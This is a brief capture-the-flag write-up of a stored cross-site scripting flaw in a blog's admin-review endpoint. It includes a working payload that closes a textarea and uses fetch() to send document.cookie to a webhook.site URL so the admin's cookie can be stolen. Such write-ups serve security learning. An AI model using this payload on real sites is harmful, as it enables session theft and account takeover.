# Challenge `Go on and censor my posts` writeup

- Vulnerability: Cross-Site Scripting (XSS)
- Where: `/posts_under_review` endpoint
- Impact: Allows an attacker to steal cookies by injecting malicious JavaScript code
- NOTE: This attack is just like the first one. Using webhook instead of a nexus machine. No need to use the `/?search=` endpoint in the URL. Hide in a textarea tag.

## Steps to reproduce

1. create webhook on webhook.site
2. get the webhook url
3. Insert a random title and content in the blogpost form. Click *Create Post*
4. Insert the following html code in the *Content* field
```html
</textarea><script>fetch('https://webhook.site/51f2fe72-d049-4daa-aafd-1f81e788f7f6', {method: 'POST', body: document.cookie});</script>
```
6. Click *Update post and send it for admin review*
7. The cookie will be displayed in the webhook site
